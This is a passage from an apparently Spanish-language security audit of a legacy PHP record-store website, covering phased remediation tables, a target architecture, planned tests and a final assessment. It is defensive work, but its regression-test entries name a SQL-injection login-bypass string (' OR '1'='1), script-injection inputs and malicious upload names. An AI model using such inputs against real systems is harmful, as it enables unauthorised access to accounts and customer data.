| 0.3 | SEC-001, SEC-002, SEC-003, SEC-005 | **Purgar el historial** de Git (`git filter-repo`) de `pass .txt`, `conexion.php`, `configuraciones_email.php`, `script_BD/*.sql`; forzar *push* y avisar a los clones | P0 | 0.1, 0.2 | **Alto**: reescritura de historial; requiere coordinación del equipo | Mediano | `git log --all -- <ruta>` vacío; ningún clone antiguo puede hacer *push* | Clonar de cero y buscar patrones de secreto en todo el historial |
| 0.4 | OPS-005, SEC-005 | Crear un **respaldo privado** de la base y de `img/` **antes** de retirar el dump | P0 | — | Bajo | Pequeño | Respaldo cifrado fuera del *webroot* y restauración verificada | Restaurar en entorno de pruebas y comparar conteos de filas |
| 0.5 | SEC-005, SEC-023 | Retirar del *webroot* el dump, `pass .txt`, los `.xlsx`/`.docx`, los `.md` internos, `pasos.txt`, `htaccess` y `*.DS_Store`; añadir `Require all denied` para `Connections/`, `script_BD/`, `.git` y extensiones sensibles | P0 | 0.4 | Bajo | Pequeño | Ninguna ruta sensible responde 200 | `curl` a cada ruta → 403/404 |
| 0.6 | SEC-009, SEC-010 | Añadir guarda común de sesión + método `POST` + CSRF en los 11 endpoints funcionales `ajax_contenido_*.php` | P0 | — | **Medio**: puede romper modales si la sesión caduca | Mediano | Petición anónima devuelve 401/403 sin efectos | Prueba automatizada anónima sobre los 11 endpoints |
| 0.7 | SEC-006, SEC-007 | Convertir los dos inicios de sesión a **sentencias preparadas** | P0 | — | Bajo | Pequeño | Inyección clásica rechazada | Prueba con `' OR '1'='1` en ambos formularios |
| 0.8 | SEC-017 | Eliminar `precio`, `artista`, `album`, `id_producto_fonarte` de la URL del carrito; leer el precio del catálogo en el servidor; validar `cantidad` | P0 | — | **Medio**: afecta al flujo de compra | Mediano | El pedido refleja siempre el precio de catálogo | Prueba con precio manipulado y con cantidad negativa |
| 0.9 | PHP-001 | Eliminar las 4 llamadas a `mysql_free_result()` | P0 | — | **Nulo** (una línea por archivo) | Pequeño | Inicio, catálogo y otros sin error fatal | `php -l` + carga de las 3 páginas con `E_ALL` |
| 0.10 | PHP-002 | Reemplazar las 3 etiquetas cortas de `admin_ver_producto_otro.php` | P0 | — | Nulo | Pequeño | El archivo compila con la configuración por omisión | `php -l` sin errores |
| 0.11 | PHP-003 | Corregir `mysql_real_escape_string` en `admin_precio_envios.php:59,90`; eliminar la definición duplicada | P0 | — | Nulo | Pequeño | Alta de tarifa de envío funcional | Alta de una tarifa en PHP 8 |
| 0.12 | SEC-013 | Exigir sesión administrativa en `reporte_excel.php` y validar fechas | P0 | 0.6 | Bajo | Pequeño | Exportación anónima rechazada | `POST` anónimo → 401 |
| 0.13 | SEC-011 | Verificar la propiedad del pedido en `ajax_contenido_ticket.php` y `estampa.php` | P0 | — | Bajo | Pequeño | Un cliente no puede leer pedidos ajenos | Prueba con dos sesiones distintas |
| 0.14 | §16.1 | **Determinar la versión de PHP de producción** y comparar el código desplegado con `HEAD` | P0 | — | Nulo (verificación) | Pequeño | Versión documentada y `diff` entre producción y repositorio | Informe de diferencias |

### 20.2 Fase 1 — Estabilización

| # | Hallazgo | Acción | Prioridad | Depende de | Riesgo | Esfuerzo | Criterio de aceptación | Prueba de regresión |
|---|---|---|---|---|---|---|---|---|
| 1.1 | SEC-008 | Migrar contraseñas a `password_hash`/`password_verify` con rehash progresivo; forzar el cambio de las administrativas | P1 | 0.7 | **Alto**: requiere flujo de cambio de contraseña | Grande | Ninguna contraseña legible en la base | Inicio de sesión con contraseña antigua y nueva |
| 1.2 | SEC-019, SEC-012 | Sustituir la totalidad de las consultas por preparadas, empezando por los ~45 puntos de §11.2 | P1 | 1.1 | Alto (volumen) | Grande | 0 concatenaciones de entrada; pruebas de inyección en verde | Batería de §22 (P-03) |
| 1.3 | SEC-018 | Token CSRF en todos los formularios y operaciones de estado; solo `POST` para escrituras | P1 | 0.6 | Medio | Mediano | `POST` sin token → 403 | Prueba automatizada de los formularios |
| 1.4 | SEC-014, SEC-016 | Escapar en la emisión en los 204 puntos (`htmlspecialchars` con `ENT_QUOTES`) | P1 | — | Bajo | Mediano | 0 emisiones sin escapar de datos de BD | Prueba con `<script>` en cada campo mostrado |
| 1.5 | SEC-015, JS-005 | Sustituir `innerHTML`/`document.write` por construcción de DOM con `textContent` | P1 | — | Bajo | Pequeño | El ticket muestra los datos como texto | Registro con nombre malicioso y apertura del ticket |
| 1.6 | SEC-021, SEC-027 | Endurecer la sesión (HttpOnly, Secure, SameSite, `use_strict_mode`, regeneración, `session_destroy`) y dejar de guardar la contraseña en sesión | P1 | — | Medio | Pequeño | Cookie con los tres flags; sesión nueva tras `login` | Inspección de cookie y cierre de sesión |
| 1.7 | SEC-020 | Autenticación + CSRF + renombrado en servidor + validación MIME/dimensiones en los 4 manejadores de subida | P1 | 1.3 | Medio | Mediano | Subida anónima rechazada; nombre generado por el servidor | Subida con nombre malicioso y doble extensión |
| 1.8 | SEC-024, OPS-004 | `display_errors=Off`, `log_errors=On` fuera del *webroot*; sustituir los 267 `die(mysqli_error())` por manejo controlado | P1 | — | Bajo | Mediano | Error provocado → mensaje genérico + entrada en registro | Provocar error y revisar registro |
| 1.9 | ARC-003 | Configuración por variables de entorno fuera del *document root* | P1 | 0.1 | Medio | Pequeño | El repositorio no contiene credenciales | Despliegue en limpio solo con variables |
| 1.10 | SEC-022, OPS-003 | Sacar `.git` del *webroot* y bloquear su acceso | P1 | — | Bajo | Pequeño | `/.git/config` → 404 | `curl` a rutas de `.git` |
| 1.11 | MNT-004, MNT-001 | Retirar los 17 archivos de respaldo/prueba y agrupar los endpoints y las páginas administrativas en carpetas | P1 | 1.2 | Medio (rutas) | Mediano | Las URLs públicas no cambian | Prueba de humo de las 12 rutas críticas |
| 1.12 | OPS-001 | Documentar y ensayar el procedimiento de despliegue y *rollback*; añadir versionado de migraciones | P1 | 1.9 | Medio | Mediano | Despliegue completo reproducible sin editar archivos | Despliegue en un entorno vacío |

### 20.3 Fase 2 — Rendimiento y datos

| # | Hallazgo | Acción | Prioridad | Depende de | Riesgo | Esfuerzo | Criterio de aceptación | Prueba de regresión |
|---|---|---|---|---|---|---|---|---|
| 2.1 | DB-003, DB-002, DB-001 | Normalizar tipos (`genero`/`categoria`/`clave_precio` a enteros, importes a `DECIMAL(10,2)`), crear índices secundarios y claves foráneas tras limpiar duplicados | P2 | 1.2 | **Alto** (migración de datos) | Grande | `EXPLAIN` sin escaneos completos en las 12 consultas críticas | Comparar resultados de las consultas antes/después sobre copia |
| 2.2 | DB-004, PHP-004 | Migrar a `utf8mb4`, `set_charset` en la conexión y eliminar los 238 `utf8_encode/decode` | P2 | 2.1 | Alto (datos) | Grande | Acentos y emojis correctos en las 4 rutas | Alta y visualización con `ñ`, `á`, emoji |
| 2.3 | DB-006 | Transacción en el alta de pedido y `last_insert_id()` en lugar de `SELECT max(id)` | P2 | 1.2 | Medio | Mediano | Sin pedidos con líneas cruzadas en prueba de concurrencia | Alta simultánea de dos pedidos |
| 2.4 | PERF-001, PERF-002 | Generar variantes de imagen (WebP) en la subida y servir con `srcset` + `loading="lazy"` | P2 | 1.7 | Medio | Grande | Peso transferido del inicio y del catálogo medido y reducido | Comparación de red antes/después en *staging* |
| 2.5 | PERF-003, PERF-004, PERF-005 | Reemplazar `RAND()` sin `LIMIT`, añadir topes por sección y usar `COUNT(*)` para paginar | P2 | 2.1 | Bajo | Mediano | `EXPLAIN` sin `filesort` masivo; inicio con tope fijo | Carga del inicio con 100 destacados |
| 2.6 | PERF-007, PERF-006 | `mod_deflate`, `Cache-Control`, `mod_expires`; extraer el CSS inline a archivo versionado | P2 | — | Bajo | Pequeño | Cabeceras presentes; 1 hoja cacheada | `curl -I` y pestaña de red |
| 2.7 | SEO-001, SEO-004, SEO-002, SEO-003 | `robots.txt`, sitemap generado, `canonical` + OG + `JSON-LD`, metadescripciones derivadas, anclar reglas de reescritura | P2 | 2.5 | Bajo | Mediano | Metadatos únicos por ficha; variantes de *slug* → 301 | Validador de datos estructurados y de sitemap |
| 2.8 | ACC-001 a ACC-005 | `<h1>` por página, `lang="es"`, `alt` descriptivo, `label`/`id` asociados, `aria-live` en regiones dinámicas | P2 | — | Bajo | Mediano | 0 hallazgos altos de axe en las 8 rutas principales | Escaneo axe + recorrido con teclado |
| 2.9 | OPS-005, OPS-006 | Respaldos automáticos verificados y *cron* real (marcado de cupones vencidos, limpieza de carritos, sitemap) | P2 | 1.12 | Bajo | Mediano | Un cupón vencido queda con `estatus` no disponible sin intervención; respaldo diario verificado | Restauración trimestral documentada |

### 20.4 Fase 3 — Mantenibilidad

| # | Hallazgo | Acción | Prioridad | Depende de | Riesgo | Esfuerzo | Criterio de aceptación | Prueba de regresión |
|---|---|---|---|---|---|---|---|---|
| 3.1 | ARC-002, MNT-002 | Eliminar las 66 copias de `GetSQLValueString` y las 22 de `isAuthorized` en favor de `lib/db.php` y `lib/auth.php` | P2 | 1.2, 1.3 | Medio | Grande | 1 sola definición de cada función | Batería de humo completa |
| 3.2 | MNT-002, SEO-002 | Capa de vista compartida: `render_head()` con metadatos y `render_flash()` | P2 | 2.7 | Medio | Mediano | Los ~40 bloques `<head>` duplicados desaparecen | Comparación de metadatos por página |
| 3.3 | MNT-003 | Lint en pre-commit, PHPStan nivel 5 sobre archivos nuevos, pruebas de humo con `curl`, CI que las ejecute | P2 | — | Bajo | Mediano | Un *PR* con error de sintaxis o ruta rota queda bloqueado | *Pull request* de prueba |
| 3.4 | JS-001, SEC-025 | Unificar jQuery 3.7.x local; eliminar la copia de 1.6.4 y el CDN de `login.php`; planificar Bootstrap 5 | P2 | 3.3 | Medio | Mediano | Una sola versión por biblioteca | Pruebas de los modales y del carrusel |
| 3.5 | JS-002, JS-003, JS-004 | *Debounce*, `encodeURIComponent`, separación `GET` (JSON) / `POST` (acción), manejo de errores | P2 | 1.3 | Medio | Mediano | 1 petición por búsqueda completada; errores visibles | Búsqueda con `&` y `'`; red desconectada |
| 3.6 | ARC-006 | Sustituir las 87 redirecciones de JavaScript por `header('Location: …', true, 303)` | P2 | — | Medio | Mediano | Escrituras responden 3xx | Verificación de `Location` en las 10 acciones principales |
| 3.7 | ARC-005 | Unificar `productos`/`productos_otros` con una tabla de variantes | P3 | 2.1 | Alto | Grande | Una sola ruta de alta y detalle | Comparación funcional de productos "otros" |
| 3.8 | MNT-006, ARC-004 | Un `README` real, un `ROADMAP` y un `CHANGELOG` de cambios desplegados; archivar planes redundantes | P2 | — | Nulo | Pequeño | Todo lo afirmado existe o está marcado `[PENDIENTE]` | Revisión: cada ruta del README responde |

### 20.5 Fase 4 — Calidad transversal

| # | Hallazgo | Acción | Prioridad | Depende de | Riesgo | Esfuerzo | Criterio de aceptación | Prueba de regresión |
|---|---|---|---|---|---|---|---|---|
| 4.1 | OPS-002 | Cabeceras de seguridad (`X-Frame-Options`, `nosniff`, `Referrer-Policy`, HSTS, CSP en `Report-Only` → aplicada) | P2 | 1.4, 1.5 | **Medio-alto**: CSP mal ajustada rompe el sitio | Mediano | Sin violaciones de CSP en el flujo completo | Navegación completa con la consola abierta |
| 4.2 | OPS-004 | Observabilidad: registro estructurado, alertas de disponibilidad y de errores, panel mínimo | P2 | 1.8 | Bajo | Mediano | Un fallo simulado genera alerta en menos de 5 minutos | Simulación de caída |
| 4.3 | MNT-003 | Cobertura de pruebas de las rutas críticas (inicio, catálogo, ficha, carrito, pedido, panel) | P2 | 3.3 | Bajo | Grande | Pruebas en verde en cada *push* | Ejecución en CI |
| 4.4 | SEC-025 | Auditoría de dependencias periódica (`composer audit`, `npm audit`, OSV) | P2 | 3.4 | Bajo | Pequeño | 0 vulnerabilidades altas abiertas | Informe de auditoría |
| 4.5 | MNT-004, CSS-001, MNT-005 | Limpieza final de archivos y CSS sin uso, código muerto y estilos inline | P3 | 3.2 | Bajo | Mediano | 0 archivos huérfanos; conteo de `style=` reducido | Revisión de referencias |
| 4.6 | ACC-006, SEO-005 | Cerrar las verificaciones pendientes (contraste, foco, 404) y fijar objetivos medibles | P3 | 2.8 | Bajo | Pequeño | Medición documentada y `ErrorDocument` con 404 real | Escaneo de accesibilidad y `curl -I` |

### 20.6 Orden recomendado y dependencias críticas

```
Fase 0  ──► 0.1 ─► 0.2 ─► 0.3        (rotación → privatización → purga del historial)
            │
            ├──► 0.4 ─► 0.5          (respaldo ANTES de retirar el dump)
            │
            └──► 0.6 / 0.7 / 0.8 / 0.9 / 0.10 / 0.11 / 0.12 / 0.13   (en paralelo)
                                    │
Fase 1  ◄───────────────────────────┘
        1.6 ─► 1.1 ─► 1.2 ─► 1.3 ─► 1.7
               │
Fase 2  ◄──────┴────► 2.1 ─► 2.2 ─► 2.3
                     2.4 / 2.5 / 2.6 / 2.7 / 2.8 / 2.9   (en paralelo, tras 2.1)
Fase 3  ◄────────────────────────────► 3.1 ─► 3.2 ─► 3.4 ─► 3.5 ─► 3.6
Fase 4  ◄─────────────────────────────────────────────► 4.1 / 4.2 / 4.3 / 4.4
```

**Regla de bloqueo:** ninguna acción de Fase 2 o posterior debe iniciarse antes de que **0.1-0.5**
estén cerradas. Cualquier trabajo de rendimiento o de rediseño realizado antes de rotar las
credenciales es trabajo sobre un sistema ya comprometido.

---

## 21. Arquitectura objetivo recomendada

### 21.1 Principio rector

**Evolución incremental, no reescritura.** El sistema cubre un dominio real y funciona (en su
entorno actual). Los defectos son de implementación transversal (datos, autorización, vista), no
de modelo de negocio. Reescribir trasladaría la lógica a otra tecnología **sin corregir** los
defectos, y añadiría el riesgo de una migración de datos personales y de un catálogo de 1 500
discos a una fecha incierta.

**No se recomienda introducir un framework MVC ni una SPA** en esta etapa. Justificación con
evidencia: (a) no existe ninguna lógica de negocio que un framework resuelva mejor —
0 funciones de dominio, 0 servicios; (b) las dos plantillas React y la aplicación Laravel de
`Plantillas/` son andamiajes de terceros sin una sola ruta conectada al negocio, lo que demuestra
que ya se intentó y no se integró; (c) el coste dominante no es la tecnología, sino la ausencia
de capas compartidas.

### 21.2 Arquitectura objetivo (incremental)

```mermaid
flowchart TB
    subgraph Pub["Capa de entrada (Apache)"]
        A1["mod_rewrite con reglas ancladas"]
        A2["Bloqueo de archivos sensibles"]
        A3["Cabeceras de seguridad + caché"]
        A4["ErrorDocument 404"]
    end

    subgraph App["Capa de aplicación (PHP 8.2, sin framework)"]
        B1["lib/db.php<br/>preparadas + utf8mb4"]
        B2["lib/auth.php<br/>sesión + roles + CSRF"]
        B3["lib/view.php<br/>head, metadatos, flash"]
        B4["lib/img.php<br/>variantes y srcset"]
        B5["lib/validate.php<br/>entrada tipada"]
    end

    subgraph Mod["Módulos por dominio (carpetas)"]
        C1["catalog/<br/>productos, géneros, categorías"]
        C2["shop/<br/>carrito, pedidos, cupones, envíos"]
        C3["admin/<br/>panel, reportes"]
        C4["api/<br/>endpoints JSON autenticados"]
        C5["mail/<br/>PHPMailer 6"]
    end

    subgraph Datos["Datos"]
        D1[("MySQL 8<br/>utf8mb4 · FK · índices<br/>DECIMAL · contraseñas hasheadas")]
        D2["storage/<br/>fuera del webroot"]
        D3["img/ variantes<br/>WebP + original"]
    end

    A1 --> Mod
    A2 --> Mod
    A3 --> Mod
    Mod --> App
    App --> D1
    B4 --> D3
    C5 --> D2
    B2 -.->|"tokens CSRF"| C3
    B5 -.->|"valida antes de"| B1
```

### 21.3 Componentes y su justificación

| Componente | Resuelve | Por qué es suficiente |
|---|---|---|
| `lib/db.php` (una función `q()` con preparadas) | SEC-012, SEC-019, DB-006 | Un único punto de acceso elimina la concatenación por diseño; sustituye 66 copias |
| `lib/auth.php` (`require_admin()`, `require_cliente()`, `csrf_token()`, `csrf_check()`) | SEC-009, SEC-010, SEC-011, SEC-018, SEC-021 | Sustituye 22 copias y cierra la omisión que dejó 9 endpoints sin guarda |
| `lib/view.php` (`head($titulo,$desc,$img)`, `flash()`) | ARC-004, SEO-002, SEO-003, ACC-001, ACC-002 | Un solo lugar para metadatos, `lang`, `canonical`, OG y mensajes flash |
| `lib/img.php` (`img_url($ruta,$w)`) | PERF-001, PERF-002 | Un solo lugar donde se decide la variante; el HTML deja de fijar 165 px |
| `lib/validate.php` | SEC-012, SEC-017, JS-006 | Tipado de entrada antes de la consulta; reglas de negocio en el servidor |
| Carpetas por dominio (`catalog/`, `shop/`, `admin/`, `api/`, `mail/`) | MNT-001 | Agrupa lo que ya está agrupado por prefijo; no exige reescribir la lógica |
| Endpoints `api/` con JSON + `POST` + CSRF | JS-003, JS-005, SEC-009 | Contrato explícito; permite al cliente distinguir éxito de error |
| Migraciones SQL numeradas | DB-007, OPS-001 | El esquema deja de ser un misterio y pasa a ser reproducible |

### 21.4 Qué conservar expresamente

1. **El modelo de datos conceptual** (24 tablas): es correcto y cubre el dominio.
2. **`alertas.php` / `pinta_alerta.php`**: el patrón de mensajes por código (lista blanca) es
   seguro y debe replicarse.
3. **La paginación con `LIMIT` + Zebra** de `catalogo.php`/`firelink.php`: correcta; solo hay que
   cambiar el conteo (PERF-005).
4. **`js/ticket_handler.js`**: el único código front-end con *timeout*, caché y manejo de error.
   Corregir el sink (`innerHTML`) y usar su estructura como referencia.
5. **La guarda de autorización homogénea** de las 19 páginas administrativas: la política es
   correcta; falta centralizarla y aplicarla a los endpoints.
6. **El filtrado por sesión** de `direcciones_envio.php` y `mi_perfil.php`: es el patrón correcto
   frente a IDOR y debe extenderse.
7. **El `301` a HTTPS** y `AddDefaultCharset`: correctos, ampliar con HSTS.
8. **El diccionario de datos del `README.md`** (§ tabla `productos`): es la mejor documentación
   existente del dominio y debe conservarse, corrigiendo los tipos declarados.

### 21.5 Qué no hacer (y por qué)

| Tentación | Por qué no |
|---|---|
| Reescribir en Laravel/React ahora | Traslada los mismos defectos sin capas; el dominio no lo exige; alto riesgo de migración de datos personales |
| Cambiar de MySQL a otro motor | Resolvería poco: los problemas son de tipos e índices, no del motor |
| Introducir un ORM | Adecuado más adelante, pero no sustituye la validación ni la autorización |
| «Arreglar» añadiendo `mysqli_real_escape_string` en cada archivo | 66 copias, mantenimiento imposible, falsa seguridad: es exactamente el estado que produjo SEC-019 |
| Actualizar todo el *stack* de golpe (Bootstrap 5 + jQuery 4 + PHP 8.4) | Cuatro migraciones simultáneas sobre un sistema sin pruebas ni CI garantizan una regresión |

---

## 22. Pruebas adicionales necesarias

Ninguna de estas pruebas se ejecutó. Son las que permitirían cerrar los hallazgos **Probables** y
**Pendientes**, y verificar las correcciones.

| ID | Prueba | Objetivo | Entorno requerido | Riesgo | Hallazgos que cierra |
|---|---|---|---|---|---|
| P-01 | Determinar la versión de PHP de producción e inventariar sus módulos | Resolver §16.1: ¿5.6, 7.x o código divergente? | Panel de DreamHost (solo lectura) | Ninguno | §16.1, MNT-007 |
| P-02 | Comparar el árbol desplegado con `HEAD` del repositorio | Confirmar la divergencia repositorio↔producción | Acceso SFTP de solo lectura | Ninguno | OPS-001 |
| P-03 | Batería de inyección SQL sobre los ~45 parámetros de §11.2 | Confirmar explotabilidad y verificar la corrección | Copia de *staging* con datos anonimizados | **Alto**: nunca contra producción | SEC-006, SEC-007, SEC-012, SEC-013, SEC-019 |
| P-04 | `EXPLAIN` / `EXPLAIN ANALYZE` de las 12 consultas críticas | Cuantificar el impacto de la falta de índices | Réplica de solo lectura de producción | Bajo | DB-002, DB-003, DB-005, PERF-003, PERF-005 |
| P-05 | Medición de rendimiento (Lighthouse y pestaña de red) del inicio, catálogo y ficha | Sustituir estimaciones por datos | *Staging* accesible | Bajo | PERF-001 a PERF-008 |
| P-06 | `composer audit` / `npm audit` / OSV sobre las dependencias | Asignar CVE concretos a las versiones | Local | Bajo | SEC-025, MNT-007 |
| P-07 | `SHOW CREATE TABLE` de producción (solo esquema) | Obtener el esquema real y compararlo con el dump | Réplica de solo lectura | Bajo | DB-001 a DB-007 |
| P-08 | Pruebas de autorización por endpoint y por rol | Verificar que ningún endpoint es alcanzable anónimo | *Staging* | Bajo | SEC-009, SEC-010, SEC-011 |
| P-09 | Pruebas de CSRF (formularios y GET destructivos) | Confirmar el cierre de SEC-018 | *Staging* | Bajo, con datos de prueba | SEC-018 |
| P-10 | Escaneo de accesibilidad (axe/Lighthouse) en 8 rutas + recorrido con teclado + medición de contraste | Cerrar ACC-006 y cuantificar ACC-001 a ACC-005 | *Staging* | Bajo | ACC-001 a ACC-006 |
| P-11 | Verificación de encabezados HTTP (`curl -I`) y de rutas sensibles | Cerrar OPS-002 y SEC-022/SEC-023 | *Staging* y producción (solo cabeceras) | Ninguno | OPS-002, SEC-022, SEC-023 |
| P-12 | Verificación de 404 y de canónicas (`curl -I`, validador de datos estructurados) | Cerrar SEO-005 y SEO-004 | *Staging* | Ninguno | SEO-004, SEO-005 |
| P-13 | Prueba de concurrencia en el alta de pedido (dos sesiones simultáneas) | Verificar la atomicidad y la condición de carrera | *Staging* | Medio (datos de prueba) | DB-006 |
| P-14 | Revisión de registros del hosting (accesos, panel, base de datos) desde 2019 | Determinar si los secretos fueron explotados | Panel de DreamHost | Ninguno | SEC-001 a SEC-005 |
| P-15 | Prueba de restauración completa del respaldo | Verificar OPS-005 | Entorno aislado | Bajo | OPS-005 |
| P-16 | Prueba de subida de archivo con nombre manipulado y contenido embebido | Confirmar la ausencia de *path traversal* y de ejecución | *Staging* | Medio | SEC-020 |
| P-17 | Verificación de la migración de contraseñas (`password_verify` + rehash) | Confirmar el cierre de SEC-008 | *Staging* con copia anonimizada | Bajo | SEC-008, SEC-027 |
| P-18 | Prueba de codificación de extremo a extremo (`ñ`, `á`, emoji) tras migrar a `utf8mb4` | Cerrar DB-004 y PHP-004 | *Staging* | Bajo | DB-004, PHP-004 |

**Requisito previo para P-03, P-08, P-09, P-13, P-16:** entorno de *staging* con **copia
anonimizada** de la base. **Nunca** deben ejecutarse contra producción ni contra el sitio público.

---

## 23. Conclusión y dictamen final

### 23.1 ¿Cuál es el estado general del código?

**Crítico en seguridad y frágil en ejecución; funcionalmente completo en dominio.**

El sistema es un monolito PHP de ~22 000 líneas en la raíz que implementa un dominio real y no
trivial (catálogo multiformato, carrito, pedidos, cupones, envíos por región, administración,
cuentas). No es un prototipo: tiene lógica de negocio operando desde 2019. Sin embargo, **no está
en condiciones de ser modificado ni de recibir tráfico hostil sin intervención previa**, por tres
razones verificadas:

1. **No puede ejecutarse en PHP ≥ 7** (`mysql_free_result` en las tres páginas principales,
   etiquetas cortas, PHPMailer 5.2.16 con `__autoload`): o producción corre PHP sin soporte, o el
   artefacto desplegado difiere del repositorio. Ambas situaciones son inaceptables y determinan
   que **la primera verificación sea saber qué se está ejecutando** (P-01, P-02).
2. **La seguridad perimetral está ausente en la capa que ejecuta**: los endpoints que escriben no
   verifican sesión, las consultas se construyen por concatenación con la función de escapado
   neutralizada, y los secretos de infraestructura están publicados en un repositorio público.
3. **No hay red de seguridad para cambiar**: cero pruebas, cero CI, cero registro de errores,
   cero respaldos verificados, cero migraciones.

### 23.2 ¿Qué está correctamente resuelto?

- El **modelo de entidad-relación conceptual** (24 tablas) cubre el dominio con una fidelidad poco
  habitual en código heredado.
- La **paginación con `LIMIT`** del catálogo y de Firelink está bien pensada.
- La **guarda de autorización administrativa** existe, es homogénea y es correcta en política
  (19 páginas, mismo bloque).
- El **filtrado por sesión** de direcciones y perfil es el patrón correcto frente a IDOR.
- El **sistema de mensajes flash por código** es seguro y centralizado.
- La **redirección forzada a HTTPS** y la declaración de charset están presentes.
- Existe **conciencia documentada del problema** (CHANGELOG de julio de 2026), lo que reduce la
  resistencia organizativa a la corrección.
- `js/ticket_handler.js` demuestra capacidad interna de escribir front-end con caché, *timeout* y
  manejo de error.

### 23.3 ¿Cuáles son los principales riesgos técnicos?

Por orden de impacto real:

1. **Secretos de infraestructura en repositorio público** (SEC-001 a SEC-005): compromiso potencial
   ya materializado en términos de exposición, con independencia de que se haya explotado.
2. **Inyección SQL con bypass de autenticación** (SEC-006, SEC-012, SEC-019).
3. **Endpoints de escritura sin autorización** (SEC-009, SEC-010) y **manipulación de precios**
   (SEC-017): impacto económico directo.
4. **Exposición de datos personales** (SEC-005, SEC-011, SEC-013).
5. **Imposibilidad de ejecutar en PHP soportado** y **divergencia repositorio↔producción**
   (PHP-001, OPS-001): impide auditar con certeza el artefacto servido.
6. **Ausencia de respaldos, registros y pruebas** (OPS-004, OPS-005, MNT-003): convierte cualquier
   incidente en potencialmente irreversible.

### 23.4 ¿Qué debe corregirse antes de realizar cambios importantes?

Estrictamente, y en este orden: **Fase 0 completa** (§20.1). Sin excepción, antes de cualquier
rediseño, actualización de dependencias o migración de datos:

- rotar y revocar todas las credenciales y privatizar el repositorio (0.1, 0.2);
- crear el respaldo privado y retirar el dump y los secretos del *webroot* (0.4, 0.5);
- cerrar los endpoints sin autorización (0.6) y las dos inyecciones de *login* (0.7);
- eliminar el precio de la URL (0.8);
- corregir las cuatro llamadas que impiden ejecutar en PHP 8 (0.9, 0.10, 0.11);
- determinar qué código y qué PHP se ejecutan en producción (0.14).

### 23.5 ¿Qué optimizaciones ofrecen mayor beneficio potencial?

Sin afirmar porcentajes (no medidos), el orden de retorno esperado por esfuerzo invertido es:

1. **Índices y tipos en la base** (DB-002, DB-003): beneficio transversal a todas las páginas, con
   cambios de esquema reversibles.
2. **Variantes de imagen + `srcset` + `loading="lazy"`** (PERF-001, PERF-002): ataca el activo de
   mayor peso del sitio (663 MB, media 408 KB, servidos a 165 px).
3. **Eliminar `ORDER BY RAND()` sin `LIMIT` y los `SELECT COUNT` con `SELECT *`** (PERF-003,
   PERF-004, PERF-005): cuatro consultas del inicio, alto impacto y bajo riesgo.
4. **Compresión y caché HTTP** (PERF-007, PERF-006): configuración, sin cambios de código.
5. **Metadatos SEO por ficha** (SEO-002, SEO-003, SEO-004): bajo esfuerzo, aprovecha datos que ya
   existen y no se usan.

### 23.6 ¿Qué componentes conviene conservar?

Los enumerados en §21.4: el modelo de datos conceptual, `alertas.php`, la paginación con `LIMIT`,
la estructura de `js/ticket_handler.js` (corrigiendo el sink), la política de autorización
administrativa, el filtrado por sesión, el diccionario de datos del `README.md` y la redirección
a HTTPS.

### 23.7 ¿Es viable mantener la arquitectura tecnológica actual?

**Sí, y es la opción recomendada.** PHP + MySQL + Apache con jQuery es una combinación adecuada
para un catálogo de 1 500 discos con comercio electrónico moderado. Los problemas identificados
se resuelven dentro de la misma tecnología:

| Problema | ¿Se resuelve sin cambiar de tecnología? |
|---|---|
| Inyección SQL | Sí: sentencias preparadas (nativas de `mysqli`) |
| XSS | Sí: escapado en la emisión |
| CSRF / autorización | Sí: una capa compartida de 2 archivos |
| Rendimiento de consultas | Sí: índices, tipos y `LIMIT` |
| Imágenes | Sí: variantes en la subida |
| SEO | Sí: un generador de metadatos |
| Observabilidad | Sí: `error_log` + alertas externas |
| Compatibilidad PHP | Sí: 6 correcciones puntuales |

**No existe evidencia en el repositorio que justifique una migración tecnológica**: no hay
problemas de concurrencia, ni de tiempo real, ni de equipos distribuidos, ni de escalado más allá
de un servidor compartido. Las plantillas React y Laravel presentes son andamiajes sin integración
y no constituyen un argumento de migración.

### 23.8 ¿Qué información falta para emitir conclusiones definitivas?

1. **Versión de PHP y módulos** realmente activos en producción (P-01).
2. **Diff entre el árbol desplegado y `HEAD`** del repositorio (P-02).
3. **Esquema real de producción** (`SHOW CREATE TABLE`) y volúmenes de filas (P-07).
4. **Planes de ejecución reales** de las 12 consultas críticas (P-04).
5. **Métricas de rendimiento reales** (P-05).
6. **Registros históricos del hosting** para determinar si los secretos fueron utilizados (P-14).
7. **Configuración del servidor** (`php.ini`, Apache, cabeceras, copias de seguridad del proveedor).
8. **Resultados de escaneo de dependencias** para asignar CVE concretos (P-06).
9. **Expectativas del negocio** sobre catálogo digital/físico híbrido, moneda y facturación con
   centavos (afecta a DB-003).
10. **Si existe un entorno de pruebas** y quién autoriza su uso (requisito de P-03, P-08, P-09).

### 23.9 ¿Cuál debería ser el siguiente paso del equipo de desarrollo?

**Uno solo, esta semana: ejecutar la Fase 0 (0.1 → 0.14) con un responsable designado por acción.**

Concretamente:

1. **Hoy:** rotar las credenciales expuestas y privatizar el repositorio (0.1, 0.2). Es una tarea
   administrativa de horas, no de desarrollo, y es la que más riesgo elimina por unidad de esfuerzo.
2. **Esta semana:** crear el respaldo privado (0.4), retirar del *webroot* el dump y los archivos
   sensibles (0.5), añadir la guarda de sesión a los 11 endpoints funcionales (0.6) y aplicar las seis
   correcciones de una línea que restauran la ejecución en PHP 8 (0.9, 0.10, 0.11).
3. **En paralelo, sin tocar código:** determinar la versión de PHP de producción y comparar el
   árbol desplegado (0.14, P-01, P-02). Hasta tener esa respuesta, **ninguna otra estimación es
   fiable**.
4. **Después:** abrir la Fase 1 con la migración de contraseñas y la sustitución de consultas por
   preparadas, que son las dos acciones que cierran la mayor superficie de ataque de forma
   definitiva.

**Recomendación de gobierno:** no iniciar ninguna nueva funcionalidad hasta cerrar la Fase 0.
Cada nueva página escrita sobre la base actual añade una copia más de `GetSQLValueString` y una
probabilidad más de repetir SEC-009.

### 23.10 Escala de madurez aplicada (definida y justificada)

Se define una escala explícita para que la valoración sea reproducible y no arbitraria:

| Nivel | Definición | ¿Se cumple? |
|---|---|---|
| **N0 — Sin control** | Sin versionado, sin documentación, sin entorno reproducible | **No**: hay Git, README y entorno documentado |
| **N1 — Heredado operativo** | Versionado y en producción, pero sin capas, sin pruebas, sin seguridad sistemática; los defectos se descubren por incidentes | **Sí** |
| **N2 — Estabilizado** | Capas mínimas compartidas, sin inyecciones, con autorización por operación, con respaldos y registros | No (objetivo de Fases 0-1) |
| **N3 — Gestionado** | Pruebas automatizadas, CI, migraciones versionadas, rendimiento medido, deuda controlada | No (objetivo de Fases 2-3) |
